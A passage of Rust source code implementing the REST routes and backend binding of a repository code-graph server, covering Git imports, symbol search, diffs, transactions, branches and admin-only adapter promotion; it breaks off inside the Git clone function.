async fn start_import<B: RestBackend>(
    backend: B,
    agent_id: String,
    request: RegisterRepoRequest,
) -> RestResult {
    let tracker = backend.import_tracker().ok_or_else(import_unsupported)?;
    let request = blocking(backend.clone(), move |b| {
        // A `git_url` import clones into the server-managed checkout once the ticket is held.
        let request = if request.git_url.is_some() {
            request
        } else {
            let repo_root = request
                .repo_root
                .as_deref()
                .ok_or_else(|| RestError::bad_request("`import: true` requires `repo_root`"))?;
            RegisterRepoRequest {
                repo_root: Some(canonical_repo_root(repo_root)?),
                ..request
            }
        };
        ensure_unique_repo_id(b, &request.repo_id)?;
        Ok(request)
    })
    .await?;
    let repo_id = request.repo_id.clone();
    let ticket = tracker
        .begin(&repo_id)
        .map_err(|ImportRunning| import_running(&repo_id))?;
    let status_url = format!("/v1/repos/{repo_id}/import-status");
    let background = request.async_import;
    let run = move |b: &B| {
        let result = run_import(b, &ticket, request, &agent_id);
        ticket.finish(result.clone().map_err(|e| e.message));
        result
    };
    if background {
        let task_backend = backend.clone();
        drop(tokio::task::spawn_blocking(move || run(&task_backend)));
        return Ok(ok_json(
            StatusCode::ACCEPTED,
            json!({
                "ok": true,
                "repo_id": repo_id,
                "imported": false,
                "state": ImportState::Running,
                "status_url": status_url,
            }),
        ));
    }
    let summary = blocking(backend, run).await?;
    Ok(ok_json(
        StatusCode::CREATED,
        json!({
            "ok": true,
            "repo_id": repo_id,
            "imported": true,
            "symbols": summary.symbols,
            "containers": summary.containers,
            "commit_id": summary.commit_id,
            "status_url": status_url,
        }),
    ))
}

/// One initial import on the blocking pool: for a `git_url`, clone first (phase `cloning`), then
/// import the fresh checkout (phase `importing`); a failed import removes that checkout again.
fn run_import<B: RestBackend>(
    backend: &B,
    ticket: &crate::repo_backend::ImportTicket,
    mut request: RegisterRepoRequest,
    agent_id: &str,
) -> Result<ImportSummary, RestError> {
    let Some(url) = request.git_url.take() else {
        return backend.import_repo(&request, agent_id);
    };
    ticket.set_phase(ImportPhase::Cloning);
    let token = request.git_token.take();
    let checkout = backend.clone_git_repo(&request.repo_id, &url, token.as_ref())?;
    drop(token);
    ticket.set_phase(ImportPhase::Importing);
    request.repo_root = Some(checkout.clone());
    let result = backend.import_repo(&request, agent_id);
    if result.is_err() {
        crate::git_clone::discard_checkout(&checkout);
    }
    result
}

/// `GET /v1/repos/{repo}/import-status` (`Read` + ACL): the repo's latest tracked initial
/// import (`running` / `succeeded` with counts / `failed` with the error), `404` if none.
async fn import_status<B: RestBackend>(
    State(backend): State<B>,
    headers: HeaderMap,
    path: Result<Path<String>, PathRejection>,
) -> RestResult {
    let Path(repo_id) = path.map_err(|e| path_error(&e))?;
    authorize(&backend, &headers, Role::Read, Some(&repo_id))?;
    let tracker = backend.import_tracker().ok_or_else(import_unsupported)?;
    let status = tracker.status(&repo_id).ok_or_else(|| {
        RestError::not_found(format!("no initial import of repo `{repo_id}` is tracked"))
    })?;
    Ok(ok_json(
        StatusCode::OK,
        json!({ "ok": true, "repo_id": repo_id, "import": status }),
    ))
}

async fn head<B: RestBackend>(
    State(backend): State<B>,
    headers: HeaderMap,
    path: Result<Path<String>, PathRejection>,
    query: Result<Query<RefQuery>, QueryRejection>,
) -> RestResult {
    let Path(repo_id) = path.map_err(|e| path_error(&e))?;
    let claims = authorize(&backend, &headers, Role::Read, Some(&repo_id))?;
    let Query(query) = query.map_err(|e| query_error(&e))?;
    let params = tool_params(vec![("ref", query.git_ref.map(Value::String))]);
    run_read_tool(backend, claims, repo_id, "head", params).await
}

async fn search<B: RestBackend>(
    State(backend): State<B>,
    headers: HeaderMap,
    path: Result<Path<String>, PathRejection>,
    query: Result<Query<SearchQuery>, QueryRejection>,
) -> RestResult {
    let Path(repo_id) = path.map_err(|e| path_error(&e))?;
    let claims = authorize(&backend, &headers, Role::Read, Some(&repo_id))?;
    let Query(query) = query.map_err(|e| query_error(&e))?;
    let q = required(query.q, "q")?;
    let mode = query.mode.unwrap_or_else(|| "hybrid".to_string());
    if !matches!(mode.as_str(), "exact" | "semantic" | "hybrid") {
        return Err(RestError::bad_request(
            "mode must be one of exact, semantic, hybrid",
        ));
    }
    let limit = bounded_limit(query.limit, SEARCH_DEFAULT_LIMIT, SEARCH_MAX_LIMIT)?;
    let params = tool_params(vec![
        ("query", Some(Value::String(q))),
        ("mode", Some(Value::String(mode))),
        ("limit", Some(json!(limit))),
        ("path_prefix", query.path_prefix.map(Value::String)),
        ("kind", query.kind.map(Value::String)),
        ("include_deps", query.include_deps.map(Value::Bool)),
        ("ref", query.git_ref.map(Value::String)),
    ]);
    run_read_tool(backend, claims, repo_id, "search_symbols", params).await
}

async fn grep<B: RestBackend>(
    State(backend): State<B>,
    headers: HeaderMap,
    path: Result<Path<String>, PathRejection>,
    query: Result<Query<GrepQuery>, QueryRejection>,
) -> RestResult {
    let Path(repo_id) = path.map_err(|e| path_error(&e))?;
    let claims = authorize(&backend, &headers, Role::Read, Some(&repo_id))?;
    let Query(query) = query.map_err(|e| query_error(&e))?;
    let pattern = required(query.pattern, "pattern")?;
    let limit = bounded_limit(query.limit, GREP_DEFAULT_LIMIT, GREP_MAX_LIMIT)?;
    let params = tool_params(vec![
        ("pattern", Some(Value::String(pattern))),
        ("limit", Some(json!(limit))),
        ("ref", query.git_ref.map(Value::String)),
    ]);
    run_read_tool(backend, claims, repo_id, "grep_graph", params).await
}

async fn callers<B: RestBackend>(
    State(backend): State<B>,
    headers: HeaderMap,
    path: Result<Path<(String, String)>, PathRejection>,
    query: Result<Query<CallersQuery>, QueryRejection>,
) -> RestResult {
    let Path((repo_id, symbol_id)) = path.map_err(|e| path_error(&e))?;
    let claims = authorize(&backend, &headers, Role::Read, Some(&repo_id))?;
    let Query(query) = query.map_err(|e| query_error(&e))?;
    let params = tool_params(vec![
        ("symbol_id", Some(Value::String(symbol_id))),
        ("ref", query.git_ref.map(Value::String)),
        ("depth", query.depth.map(|d| json!(d))),
    ]);
    run_read_tool(backend, claims, repo_id, "callers", params).await
}

async fn graph_health<B: RestBackend>(
    State(backend): State<B>,
    headers: HeaderMap,
    path: Result<Path<String>, PathRejection>,
    query: Result<Query<GraphHealthQuery>, QueryRejection>,
) -> RestResult {
    let Path(repo_id) = path.map_err(|e| path_error(&e))?;
    let claims = authorize(&backend, &headers, Role::Read, Some(&repo_id))?;
    let Query(query) = query.map_err(|e| query_error(&e))?;
    let top = bounded_limit(query.top, 10, 100)?;
    let params = tool_params(vec![
        ("top", Some(json!(top))),
        ("ref", query.git_ref.map(Value::String)),
    ]);
    run_read_tool(backend, claims, repo_id, "graph_health", params).await
}

async fn list_unresolved<B: RestBackend>(
    State(backend): State<B>,
    headers: HeaderMap,
    path: Result<Path<String>, PathRejection>,
    query: Result<Query<UnresolvedQuery>, QueryRejection>,
) -> RestResult {
    let Path(repo_id) = path.map_err(|e| path_error(&e))?;
    let claims = authorize(&backend, &headers, Role::Read, Some(&repo_id))?;
    let Query(query) = query.map_err(|e| query_error(&e))?;
    let limit = bounded_limit(query.limit, 50, 1000)?;
    let params = tool_params(vec![
        ("limit", Some(json!(limit))),
        ("path_prefix", query.path_prefix.map(Value::String)),
        ("language", query.language.map(Value::String)),
        ("category", query.category.map(Value::String)),
        ("include_deps", query.include_deps.map(Value::Bool)),
        ("ref", query.git_ref.map(Value::String)),
    ]);
    run_read_tool(backend, claims, repo_id, "list_unresolved", params).await
}

/// Legacy `GET /v1/repos/{repo}/commits` (`log_commits` forwarding); the v4 full-DAG view
/// ([`crate::history_api::repo_commits`]) delegates here when no v4 query key is present.
pub(crate) async fn commits<B: RestBackend>(
    State(backend): State<B>,
    headers: HeaderMap,
    path: Result<Path<String>, PathRejection>,
    query: Result<Query<CommitsQuery>, QueryRejection>,
) -> RestResult {
    let Path(repo_id) = path.map_err(|e| path_error(&e))?;
    let claims = authorize(&backend, &headers, Role::Read, Some(&repo_id))?;
    let Query(query) = query.map_err(|e| query_error(&e))?;
    let limit = bounded_limit(query.limit, COMMITS_DEFAULT_LIMIT, COMMITS_MAX_LIMIT)?;
    let params = tool_params(vec![
        ("limit", Some(json!(limit))),
        ("ref", query.git_ref.map(Value::String)),
    ]);
    run_read_tool(backend, claims, repo_id, "log_commits", params).await
}

async fn commit_info<B: RestBackend>(
    State(backend): State<B>,
    headers: HeaderMap,
    path: Result<Path<(String, String)>, PathRejection>,
) -> RestResult {
    let Path((repo_id, commit_id)) = path.map_err(|e| path_error(&e))?;
    let claims = authorize(&backend, &headers, Role::Read, Some(&repo_id))?;
    let params = tool_params(vec![("commit_id", Some(Value::String(commit_id)))]);
    run_read_tool(backend, claims, repo_id, "commit_info", params).await
}

async fn diff<B: RestBackend>(
    State(backend): State<B>,
    headers: HeaderMap,
    path: Result<Path<String>, PathRejection>,
    query: Result<Query<DiffQuery>, QueryRejection>,
) -> RestResult {
    let Path(repo_id) = path.map_err(|e| path_error(&e))?;
    let claims = authorize(&backend, &headers, Role::Read, Some(&repo_id))?;
    let Query(query) = query.map_err(|e| query_error(&e))?;
    if query.commit.is_some() && (query.from.is_some() || query.to.is_some()) {
        return Err(RestError::bad_request(
            "commit cannot be combined with from or to",
        ));
    }
    let params = json!({
        "commit_id": query.commit,
        "from": query.from,
        "to": query.to,
        "path_prefix": query.path_prefix,
        "max_bytes": query.max_bytes,
    });
    run_read_tool(backend, claims, repo_id, "diff_refs", params).await
}

async fn commit_diff(
    State(state): State<AppState>,
    headers: HeaderMap,
    path: Result<Path<(String, String)>, PathRejection>,
) -> RestResult {
    let Path((repo_id, commit_id)) = path.map_err(|error| path_error(&error))?;
    let claims = authorize(&state, &headers, Role::Read, Some(&repo_id))?;
    let diff = blocking(state, move |state| {
        let params = json!({ "commit_id": commit_id });
        let mut diff = state.call_tool(&repo_id, &claims, "diff_refs", &params)?;
        let target = diff["to"]
            .as_str()
            .ok_or_else(|| RestError::internal("commit diff did not identify its target"))?;
        let handle = repo_handle(state, &repo_id)?;
        let store = handle.store();
        let commit = store
            .get_commit(target)
            .map_err(|error| RestError::internal(format!("cannot read diff target: {error}")))?;
        let changes = diff["symbols"]
            .as_array_mut()
            .ok_or_else(|| RestError::internal("commit diff did not include symbol changes"))?;
        // Analyze every written symbol, not only the visible rows: `diff_refs` bounds its patch
        // size and omits metadata-only changes (moves, renames, scope moves, reorders).
        let changed_ids: Vec<String> = changes
            .iter()
            .filter_map(|change| change["symbol_id"].as_str().map(str::to_owned))
            .chain(commit.written_symbols.iter().cloned())
            .collect();
        let mut impact =
            crate::commit_impact::analyze_commit_impact(store.as_ref(), &commit, &changed_ids);
        let merge = |mut row: Value, meta: crate::commit_impact::SymbolImpactMeta| {
            let category = meta.category;
            if let (Some(fields), Value::Object(extra)) = (row.as_object_mut(), json!(meta)) {
                fields.extend(extra);
            }
            (category, row)
        };
        let mut sorted = Vec::with_capacity(changes.len());
        for change in std::mem::take(changes) {
            let meta = change["symbol_id"]
                .as_str()
                .and_then(|id| impact.symbols.remove(id))
                .unwrap_or_else(|| {
                    crate::commit_impact::SymbolImpactMeta::fallback(
                        change["name"].as_str().unwrap_or_default(),
                        change["kind"].as_str().unwrap_or_default(),
                        change["path"].as_str().unwrap_or_default(),
                        change["status"].as_str().unwrap_or_default(),
                        change["contract_changed"].as_bool().unwrap_or_default(),
                    )
                });
            sorted.push(merge(change, meta));
        }
        // Metadata-only changes (no body or contract edit) that `diff_refs` left out.
        for (symbol_id, mut meta) in std::mem::take(&mut impact.symbols) {
            let Some(entry) = meta.entry.take() else {
                continue;
            };
            let row = json!({
                "symbol_id": symbol_id,
                "name": entry.name,
                "kind": entry.kind,
                "path": entry.path,
                "status": "modified",
                "contract_changed": false,
                "diff": "",
            });
            sorted.push(merge(row, meta));
        }
        sorted.sort_by_key(|(category, _)| *category);
        changes.extend(sorted.into_iter().map(|(_, change)| change));
        diff["changes"] = json!(changes);
        diff["impact_summary"] = json!(impact.summary);
        diff["refactors"] = json!(impact.refactors);
        Ok(diff)
    })
    .await?;
    Ok(ok_json(StatusCode::OK, diff))
}

async fn symbol<B: RestBackend>(
    State(backend): State<B>,
    headers: HeaderMap,
    path: Result<Path<(String, String)>, PathRejection>,
    query: Result<Query<SymbolQuery>, QueryRejection>,
) -> RestResult {
    let Path((repo_id, symbol_id)) = path.map_err(|e| path_error(&e))?;
    let claims = authorize(&backend, &headers, Role::Read, Some(&repo_id))?;
    let Query(query) = query.map_err(|e| query_error(&e))?;
    let params = tool_params(vec![
        ("symbol_id", Some(Value::String(symbol_id))),
        ("ref", query.git_ref.map(Value::String)),
        ("tx_id", query.tx_id.map(Value::String)),
    ]);
    run_read_tool(backend, claims, repo_id, "read_symbol", params).await
}

fn tx_body(repo_id: &str, tx: &DurableTxMeta) -> Value {
    json!({ "ok": true, "repo_id": repo_id, "tx": tx })
}

async fn begin_tx<B: RestBackend>(
    State(backend): State<B>,
    headers: HeaderMap,
    path: Result<Path<String>, PathRejection>,
    body: Bytes,
) -> RestResult {
    let Path(repo_id) = path.map_err(|e| path_error(&e))?;
    let claims = authorize(&backend, &headers, Role::Commit, Some(&repo_id))?;
    let request: BeginTxRequest = parse_body(&body, true)?;
    if let Some(lease_ms) = request.lease_ms
        && !(1..=MAX_LEASE_MS).contains(&lease_ms)
    {
        return Err(RestError::bad_request(format!(
            "lease_ms must be between 1 and {MAX_LEASE_MS}"
        )));
    }
    let repo = repo_id.clone();
    let tx = blocking(backend, move |b| b.begin_tx(&repo, &claims, &request)).await?;
    let location = format!("/v1/repos/{repo_id}/tx/{}", tx.tx_id);
    let mut response = ok_json(StatusCode::CREATED, tx_body(&repo_id, &tx));
    if let Ok(value) = HeaderValue::from_str(&location) {
        response.headers_mut().insert(header::LOCATION, value);
    }
    Ok(response)
}

/// Authorize `Role::Commit` + ACL, load the tx and check ownership.
async fn owned_tx<B: RestBackend>(
    backend: &B,
    headers: &HeaderMap,
    repo_id: &str,
    tx_id: &str,
) -> Result<DurableTxMeta, RestError> {
    let claims = authorize(backend, headers, Role::Commit, Some(repo_id))?;
    let (repo, tx_key) = (repo_id.to_string(), tx_id.to_string());
    let tx = blocking(backend.clone(), move |b| b.get_tx(&repo, &tx_key)).await?;
    ensure_tx_owner(&claims, &tx)?;
    Ok(tx)
}

async fn get_tx<B: RestBackend>(
    State(backend): State<B>,
    headers: HeaderMap,
    path: Result<Path<(String, String)>, PathRejection>,
) -> RestResult {
    let Path((repo_id, tx_id)) = path.map_err(|e| path_error(&e))?;
    let tx = owned_tx(&backend, &headers, &repo_id, &tx_id).await?;
    Ok(ok_json(StatusCode::OK, tx_body(&repo_id, &tx)))
}

async fn heartbeat_tx<B: RestBackend>(
    State(backend): State<B>,
    headers: HeaderMap,
    path: Result<Path<(String, String)>, PathRejection>,
) -> RestResult {
    let Path((repo_id, tx_id)) = path.map_err(|e| path_error(&e))?;
    owned_tx(&backend, &headers, &repo_id, &tx_id).await?;
    let repo = repo_id.clone();
    let tx = blocking(backend, move |b| b.heartbeat_tx(&repo, &tx_id)).await?;
    Ok(ok_json(StatusCode::OK, tx_body(&repo_id, &tx)))
}

async fn abort_tx<B: RestBackend>(
    State(backend): State<B>,
    headers: HeaderMap,
    path: Result<Path<(String, String)>, PathRejection>,
) -> RestResult {
    let Path((repo_id, tx_id)) = path.map_err(|e| path_error(&e))?;
    owned_tx(&backend, &headers, &repo_id, &tx_id).await?;
    let repo = repo_id.clone();
    let tx = blocking(backend, move |b| b.abort_tx(&repo, &tx_id)).await?;
    let mut body = tx_body(&repo_id, &tx);
    body["aborted"] = Value::Bool(true);
    Ok(ok_json(StatusCode::OK, body))
}

/// Authorize `Role::Commit` + ACL + tx ownership, then run tx dry run `tool` (`diff_tx` /
/// `preview_tx`) on the caller's own open transaction (`tx_id` = its durable id).
async fn run_tx_tool<B: RestBackend>(
    backend: B,
    headers: &HeaderMap,
    repo_id: String,
    tx_id: String,
    tool: &'static str,
    params: Value,
) -> RestResult {
    let claims = authorize(&backend, headers, Role::Commit, Some(&repo_id))?;
    let (repo, tx_key) = (repo_id.clone(), tx_id.clone());
    let tx = blocking(backend.clone(), move |b| b.get_tx(&repo, &tx_key)).await?;
    ensure_tx_owner(&claims, &tx)?;
    let (repo, tx_key) = (repo_id.clone(), tx_id.clone());
    let result = blocking(backend, move |b| {
        b.call_tx_tool(&repo, &claims, &tx_key, tool, &params)
    })
    .await?;
    Ok(ok_json(
        StatusCode::OK,
        json!({ "ok": true, "repo_id": repo_id, "tx_id": tx_id, "result": result }),
    ))
}

/// `GET /v1/repos/{repo}/tx/{tx_id}/diff`: read-only unified diff of the caller's open tx.
async fn tx_diff<B: RestBackend>(
    State(backend): State<B>,
    headers: HeaderMap,
    path: Result<Path<(String, String)>, PathRejection>,
    query: Result<Query<TxDiffQuery>, QueryRejection>,
) -> RestResult {
    let Path((repo_id, tx_id)) = path.map_err(|e| path_error(&e))?;
    let Query(query) = query.map_err(|e| query_error(&e))?;
    let params = tool_params(vec![
        ("path", query.path.map(Value::String)),
        ("symbol_id", query.symbol_id.map(Value::String)),
        ("context_lines", query.context_lines.map(|n| json!(n))),
    ]);
    run_tx_tool(backend, &headers, repo_id, tx_id, "diff_tx", params).await
}

/// `GET` / `POST /v1/repos/{repo}/tx/{tx_id}/preview`: pre-commit validation dry run of the
/// caller's open tx (never commits or closes it).
async fn tx_preview<B: RestBackend>(
    State(backend): State<B>,
    headers: HeaderMap,
    path: Result<Path<(String, String)>, PathRejection>,
) -> RestResult {
    let Path((repo_id, tx_id)) = path.map_err(|e| path_error(&e))?;
    run_tx_tool(backend, &headers, repo_id, tx_id, "preview_tx", json!({})).await
}

/// Run one branch tool (`create_branch` / `list_branches` / `delete_branch`) for an
/// already-authorized caller and answer with `status`.
async fn run_branch_tool<B: RestBackend>(
    backend: B,
    claims: AgentClaims,
    repo_id: String,
    tool: &'static str,
    params: Value,
    status: StatusCode,
) -> RestResult {
    let response_repo = repo_id.clone();
    let result = blocking(backend, move |b| {
        b.call_tool(&repo_id, &claims, tool, &params)
    })
    .await?;
    Ok(ok_json(
        status,
        json!({ "ok": true, "repo_id": response_repo, "result": result }),
    ))
}

/// `GET /v1/repos/{repo}/branches` (`Read`): every ref sorted by name.
async fn list_branches<B: RestBackend>(
    State(backend): State<B>,
    headers: HeaderMap,
    path: Result<Path<String>, PathRejection>,
) -> RestResult {
    let Path(repo_id) = path.map_err(|e| path_error(&e))?;
    let claims = authorize(&backend, &headers, Role::Read, Some(&repo_id))?;
    run_branch_tool(
        backend,
        claims,
        repo_id,
        "list_branches",
        json!({}),
        StatusCode::OK,
    )
    .await
}

/// `POST /v1/repos/{repo}/branches` (`Commit`), body `{ "name", "from_ref"? }`: `201` with the
/// new branch, `409` when it already exists.
async fn create_branch<B: RestBackend>(
    State(backend): State<B>,
    headers: HeaderMap,
    path: Result<Path<String>, PathRejection>,
    body: Bytes,
) -> RestResult {
    let Path(repo_id) = path.map_err(|e| path_error(&e))?;
    let claims = authorize(&backend, &headers, Role::Commit, Some(&repo_id))?;
    let request: CreateBranchRequest = parse_body(&body, false)?;
    let params = tool_params(vec![
        ("name", Some(Value::String(request.name))),
        ("from_ref", request.from_ref.map(Value::String)),
    ]);
    run_branch_tool(
        backend,
        claims,
        repo_id,
        "create_branch",
        params,
        StatusCode::CREATED,
    )
    .await
}

/// `DELETE /v1/repos/{repo}/branches/{*name}` (`Commit`). The catch-all segment keeps slashes,
/// so `DELETE /v1/repos/sace/branches/proto/experiment` deletes `proto/experiment` (a
/// percent-encoded `proto%2Fexperiment` works too). `main` and refs with an open transaction
/// are refused.
async fn delete_branch<B: RestBackend>(
    State(backend): State<B>,
    headers: HeaderMap,
    path: Result<Path<(String, String)>, PathRejection>,
) -> RestResult {
    let Path((repo_id, name)) = path.map_err(|e| path_error(&e))?;
    let claims = authorize(&backend, &headers, Role::Commit, Some(&repo_id))?;
    run_branch_tool(
        backend,
        claims,
        repo_id,
        "delete_branch",
        json!({ "name": name }),
        StatusCode::OK,
    )
    .await
}

// The static diff route also handles DELETE for the branch named `diff`.
async fn delete_diff_branch(
    state: State<AppState>,
    headers: HeaderMap,
    path: Result<Path<String>, PathRejection>,
) -> RestResult {
    let path = path.map(|Path(repo_id)| Path((repo_id, "diff".to_owned())));
    delete_branch(state, headers, path).await
}

/// `POST /v1/admin/reload`: admin with a global (`*`) grant only, since it swaps the token set
/// and the repo registry of the whole server.
async fn admin_reload<B: RestBackend>(State(backend): State<B>, headers: HeaderMap) -> RestResult {
    let claims = authorize(&backend, &headers, Role::Admin, None)?;
    if !claims.repos.iter().any(|r| r == crate::auth::ALL_REPOS) {
        return Err(RestError::forbidden(
            "admin reload requires a token granted on every repo (`*`)",
        ));
    }
    let report = blocking(backend, B::reload).await?;
    Ok(ok_json(StatusCode::OK, report))
}

/// REST rendering of a [`PromotionError`] (`422 promotion_failed` carries `path` + `reason`).
pub fn promotion_error(err: &PromotionError) -> RestError {
    let status =
        StatusCode::from_u16(err.http_status()).unwrap_or(StatusCode::INTERNAL_SERVER_ERROR);
    let rest = RestError::new(status, err.code(), err.to_string());
    match err {
        PromotionError::Failed { path, reason } => {
            let mut detail = serde_json::Map::new();
            detail.insert("path".into(), Value::String(path.clone()));
            detail.insert("reason".into(), Value::String(reason.clone()));
            rest.with_detail(detail)
        }
        _ => rest,
    }
}

/// `POST /v1/repos/{repo}/adapters`: atomic live adapter promotion.
///
/// RBAC runs BEFORE the body is read: `401` without a valid token, `403` unless the token is
/// Admin on `{repo}`. A spec that runs an external program (any non-`builtin` adapter)
/// additionally needs an Admin token granted on every repo (`*`), since it executes on the
/// server host. Then `400` (malformed / empty / duplicate specs, bad body), `404` (unknown
/// repo), `409` (language already registered, promotion in progress, `main` conflict),
/// `422 promotion_failed` (spawn / import / diagnostic / byte-exact gate; nothing mutated).
async fn add_adapters<B: RestBackend>(
    State(backend): State<B>,
    headers: HeaderMap,
    path: Result<Path<String>, PathRejection>,
    body: Bytes,
) -> RestResult {
    let Path(repo_id) = path.map_err(|e| path_error(&e))?;
    let claims = authorize(&backend, &headers, Role::Admin, Some(&repo_id))?;
    validate_repo_id(&repo_id)?;
    let body: AddAdaptersBody = parse_body(&body, false)?;
    let raw = match (body.adapters, body.adapter) {
        (Some(list), None) => list,
        (None, Some(one)) => vec![one],
        (Some(_), Some(_)) => {
            return Err(RestError::bad_request(
                "give either `adapters` (array) or `adapter` (string), not both",
            ));
        }
        (None, None) => {
            return Err(RestError::bad_request(
                "`adapters` (array of specs) or `adapter` (one spec) is required",
            ));
        }
    };
    let specs = promote::parse_adapter_specs(&raw).map_err(|e| promotion_error(&e))?;
    if let Some((language, _)) = specs.iter().find(|s| promote::is_command_adapter(s))
        && !claims.repos.iter().any(|r| r == crate::auth::ALL_REPOS)
    {
        return Err(RestError::forbidden(format!(
            "adapter `{language}` runs an external program on the server: it requires an admin \
             token granted on every repo (`*`)"
        )));
    }
    let agent_id = match body.agent_id {
        None => claims.agent_id.clone(),
        Some(agent) => {
            let agent = agent.trim().to_string();
            if agent.is_empty()
                || agent.len() > MAX_AGENT_ID_LEN
                || agent.chars().any(char::is_control)
            {
                return Err(RestError::bad_request(format!(
                    "agent_id must be 1..={MAX_AGENT_ID_LEN} printable characters"
                )));
            }
            agent
        }
    };
    let request = AddAdaptersRequest {
        adapters: specs,
        promote: body.promote.unwrap_or(true),
        agent_id,
    };
    let outcome = blocking(backend, move |b| b.add_adapters(&repo_id, &claims, request)).await?;
    Ok(ok_json(
        StatusCode::OK,
        json!({
            "ok": true,
            "repo_id": outcome.repo_id,
            "adapters_added": promote::specs_json(&outcome.adapters_added),
            "adapters": promote::specs_json(&outcome.adapters),
            "promoted_containers": outcome.promoted_containers,
            "symbols_created": outcome.symbols_created,
            "commit_id": outcome.commit_id,
        }),
    ))
}

/// REST routes over any [`RestBackend`] (tests mount it on a fake backend).
pub fn router<B: RestBackend>() -> Router<B> {
    Router::new()
        .route("/healthz", get(healthz))
        .route("/readyz", get(readyz::<B>))
        .route("/v1/repos", get(list_repos::<B>).post(register_repo::<B>))
        .route("/v1/repos/new", post(new_project::create_new_project::<B>))
        .route("/v1/repos/{repo}/head", get(head::<B>))
        .route("/v1/repos/{repo}/import-status", get(import_status::<B>))
        .route("/v1/repos/{repo}/search", get(search::<B>))
        .route("/v1/repos/{repo}/grep", get(grep::<B>))
        .route("/v1/repos/{repo}/callers/{symbol_id}", get(callers::<B>))
        .route("/v1/repos/{repo}/graph_health", get(graph_health::<B>))
        .route("/v1/repos/{repo}/unresolved", get(list_unresolved::<B>))
        .route("/v1/repos/{repo}/diff", get(diff::<B>))
        .route(
            "/v1/repos/{repo}/commits",
            get(crate::history_api::repo_commits::<B>),
        )
        .route(
            "/v1/repos/{repo}/commits/{commit_id}",
            get(commit_info::<B>),
        )
        .route("/v1/repos/{repo}/symbols/{symbol_id}", get(symbol::<B>))
        .route(
            "/v1/repos/{repo}/branches",
            get(list_branches::<B>).post(create_branch::<B>),
        )
        .route(
            "/v1/repos/{repo}/branches/{*name}",
            axum::routing::delete(delete_branch::<B>),
        )
        .route("/v1/repos/{repo}/adapters", post(add_adapters::<B>))
        .route("/v1/repos/{repo}/tx", post(begin_tx::<B>))
        .route(
            "/v1/repos/{repo}/tx/{tx_id}",
            get(get_tx::<B>).delete(abort_tx::<B>),
        )
        .route(
            "/v1/repos/{repo}/tx/{tx_id}/heartbeat",
            post(heartbeat_tx::<B>),
        )
        .route("/v1/repos/{repo}/tx/{tx_id}/diff", get(tx_diff::<B>))
        .route(
            "/v1/repos/{repo}/tx/{tx_id}/preview",
            get(tx_preview::<B>).post(tx_preview::<B>),
        )
        .route("/v1/repos/{repo}/git/status", get(git::git_status::<B>))
        .route("/v1/repos/{repo}/git/pull", post(git::git_pull::<B>))
        .route("/v1/repos/{repo}/git/pr", post(git::git_pr::<B>))
        .route("/v1/repos/{repo}/deps", post(deps::manage_deps::<B>))
        .route(
            "/v1/repos/{repo}/git/commits",
            get(crate::history_api::repo_git_commits::<B>),
        )
        .route(
            "/v1/repos/{repo}/git/commits/{sha}/diff",
            get(crate::history_api::repo_git_commit_diff::<B>),
        )
        .route("/v1/admin/reload", post(admin_reload::<B>))
}

/// Production binding over the shared [`AppState`].
///
/// Bearer tokens: [`crate::auth::TokenStore::verify_bearer`]. Repos: [`crate::registry`].
/// Read tools run a fresh [`McpServer`] on a dedicated read connection to the repo's `SQLite`
/// WAL DB (the registry's shared store is `&`-only, `McpServer::handle` needs `&mut`).
/// Transactions: the repo's [`crate::tx_store::DurableTxStore`]; the REST layer has already
/// checked ownership, so the owner's `agent_id` is passed through.
impl RestBackend for AppState {
    fn authenticate(&self, bearer_token: &str) -> Option<AgentClaims> {
        self.auth.verify_bearer(bearer_token).ok()
    }

    fn readiness(&self) -> Result<Readiness, RestError> {
        Ok(Readiness {
            repo_count: self.registry.list().len(),
            token_count: self.auth.token_count(),
        })
    }

    fn list_repos(&self) -> Vec<RepoSummary> {
        self.registry.list().into_iter().map(repo_summary).collect()
    }

    fn register_repo(&self, request: &RegisterRepoRequest) -> Result<RepoSummary, RestError> {
        let adapters = crate::registry::registration_adapters(
            crate::registry::parse_adapter_specs(&request.adapters)
                .map_err(|e| registry_error(&e))?,
            &self.registry.config().default_adapters,
            request.default_text_fallback.unwrap_or(true),
        );
        let entry = self
            .registry
            .new_entry(&request.repo_id, request.repo_root.clone(), adapters)
            .map_err(|e| registry_error(&e))?;
        if let Some(db_path) = &request.db_path
            && *db_path != entry.db_path
        {
            return Err(RestError::bad_request(format!(
                "db_path must be `{}` (derived from data_dir and repo_id)",
                entry.db_path.display()
            )));
        }
        self.registry
            .register_repo(entry.clone())
            .map_err(|e| registry_error(&e))?;
        Ok(repo_summary(entry))
    }

    fn import_tracker(&self) -> Option<Arc<ImportTracker>> {
        Some(Arc::clone(&self.imports))
    }

    fn import_repo(
        &self,
        request: &RegisterRepoRequest,
        agent_id: &str,
    ) -> Result<ImportSummary, RestError> {
        let repo_root = request
            .repo_root
            .as_deref()
            .ok_or_else(|| RestError::bad_request("`import: true` requires `repo_root`"))?;
        let expected = self
            .registry
            .db_path_for(&request.repo_id)
            .map_err(|e| registry_error(&e))?;
        if let Some(db_path) = &request.db_path
            && *db_path != expected
        {
            return Err(RestError::bad_request(format!(
                "db_path must be `{}` (derived from data_dir and repo_id)",
                expected.display()
            )));
        }
        let adapters = crate::registry::registration_adapters(
            crate::registry::parse_adapter_specs(&request.adapters)
                .map_err(|e| registry_error(&e))?,
            &self.registry.config().default_adapters,
            request.default_text_fallback.unwrap_or(true),
        );
        if request.auto_sync_secs.is_some() && sace_git::clean_head_sha(repo_root).is_none() {
            return Err(RestError::bad_request(
                "auto_sync_secs requires a clean initial Git checkout",
            ));
        }
        let mut entry = self
            .registry
            .new_entry(&request.repo_id, Some(repo_root.into()), adapters)
            .map_err(|e| registry_error(&e))?;
        entry.auto_sync_secs = request.auto_sync_secs;
        crate::repo_backend::import_fail_closed_with(&self.registry, &request.repo_id, || {
            self.registry
                .import_configured_repo(entry, repo_root, agent_id)
        })
        .map_err(|e| registry_error(&e))
    }

    fn create_project(
        &self,
        request: &crate::project_new::NewProjectRequest,
        agent_id: &str,
    ) -> Result<crate::project_new::NewProjectSummary, RestError> {
        new_project::create_project_on_state(self, request, agent_id)
    }

    fn clone_git_repo(
        &self,
        repo_id: &str,
        git_url: &str,
        git_token: Option<&GitToken>,
    ) -> Result<PathBuf, RestError> {
        crate::registry::validate_repo_id(repo_id).map_err(|e| registry_error(&e))?;
        let dest = crate::git_clone::checkout_dir(&self.registry.config().data_dir, repo_id);
        crate::git_clone::clone_checkout(
            git_url,
            git_token.map(GitToken::expose),
            &dest,
            self.clock.as_ref(),
        )
        .map_err(|e| match e {
